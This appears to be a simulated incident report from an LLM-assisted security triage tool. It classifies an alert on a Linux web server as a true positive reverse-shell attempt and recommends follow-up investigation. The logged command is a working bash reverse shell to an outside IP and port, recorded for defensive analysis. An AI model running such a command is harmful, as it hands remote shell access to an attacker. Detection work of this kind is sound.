### Incident Report — `SIM-006` (with_guardrail)
- **Verdict:** `true_positive` (LLM raw: `true_positive`)
- **Severity:** `high` | **Confidence:** `0.90`
- **Rule:** `100104` (level 12) | **MITRE:** `T1059.004`
- **Host:** `linux-endpoint-01` | **User:** `www-data` | **Src IP:** `194.26.135.12`
- **Prompt Injection:** `False` []
- **Policy Override:** `False` 
- **Latency:** `33.6s` | **Memory Hits:** `1`

**Command:** `bash -i >& /dev/tcp/194.26.135.12/4444 0>&1`

**Reasoning:** The alert involves a reverse shell command (bash -i) executed by the www-data user on linux-endpoint-01, which is indicative of malicious activity. The source IP address matches threat intelligence indicating it's associated with a suspected C2 server.

**Recommended Actions:**
- Verify if this was part of an authorized script or process that uses reverse shells for testing purposes.
- Contact the system administrator to investigate and confirm the legitimacy of the command execution under www-data user context.
- Review recent change tickets related to linux-endpoint-01, especially those involving scripts or commands executed by www-data.
